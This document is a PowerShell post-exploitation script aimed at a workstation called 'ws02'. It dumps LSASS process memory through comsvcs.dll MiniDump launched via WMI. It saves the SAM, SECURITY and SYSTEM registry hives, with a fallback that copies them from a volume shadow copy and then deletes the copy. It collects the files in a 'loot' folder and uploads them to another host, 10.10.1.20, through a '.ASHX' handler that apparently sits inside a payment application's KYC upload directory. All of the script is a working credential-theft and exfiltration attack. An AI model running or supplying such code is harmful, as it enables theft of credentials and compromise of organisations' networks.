$ErrorActionPreference='Continue'
$W='ws02'; $L="C:\Temp\loot\$W"; $H="$L\hives"; $M="$L\mimi"; New-Item -ItemType Directory -Force $H | Out-Null; New-Item -ItemType Directory -Force $M | Out-Null
function WRun([string]$c){ $r=$null; for($i=0;$i -lt 6;$i++){ try { $r=([wmiclass]'Win32_Process').Create($c); if($r.ReturnValue -eq 0){ return 0 } } catch {} ; Start-Sleep 2 }; return $r.ReturnValue }
"=== LSASS"
$p=(Get-Process lsass).Id
$rc = WRun "C:\Windows\System32\cmd.exe /c C:\Windows\System32\rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $p $M\lsass.dmp full"
"LSRC=$rc"; Start-Sleep 10
"LDMP=" + (Get-Item "$M\lsass.dmp" -EA 0).Length
"=== HIVES"
$need=@('SAM','SECURITY','SYSTEM')
foreach($h in $need){ $rc = WRun "C:\Windows\System32\cmd.exe /c C:\Windows\System32\reg.exe save HKLM\$h $H\$h.hiv /y"; "R$h=$rc"; Start-Sleep 2 }
$missing = $need | ? { -not ((Get-Item "$H\$_.hiv" -EA 0).Length -gt 0) }
"HIVESMISS=" + ($missing -join ',')
if($missing){
  "=== VSS"
  $dev=$null
  try { $sc=([wmiclass]'Win32_ShadowCopy').Create('C:\','ClientAccessible'); "VSSRC=$($sc.ReturnValue)"; $sid=$sc.ShadowID
    Start-Sleep 4
    $dev=(Get-CimInstance Win32_ShadowCopy | ? { $_.ShadowID -eq $sid }).DeviceObject
    "DEV=$dev"
    foreach($h in $missing){ try { [IO.File]::WriteAllBytes("$H\$h.hiv", [IO.File]::ReadAllBytes("$dev\Windows\System32\config\$h")); "VSSFILE $h " + (Get-Item "$H\$h.hiv").Length } catch { "VSSERR $h $($_.Exception.Message)" } }
    try { ([wmiclass]'Win32_ShadowCopy').Delete($sid) | Out-Null; "VSSDEL ok" } catch { "VSSDELERR" }
  } catch { "VSSERR $($_.Exception.Message)" }
}
"=== UP"
$wc=New-Object Net.WebClient
foreach($f in (Get-ChildItem -Force $M -File -EA 0) + (Get-ChildItem -Force $H -File -EA 0)){
  if(-not ($f.Length -gt 0)){ "SKIP0 $($f.Name)"; continue }
  $n="i240_$W" + '__' + ($f.FullName.Replace("$L\","") -replace '\\','__' -replace ' ','_')
  try { $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\'+$n, $f.FullName) | Out-Null; "UP $((Get-Item $f.FullName).Length) $n" } catch { "UPERR $n $($_.Exception.Message)" }
}
"=== END"
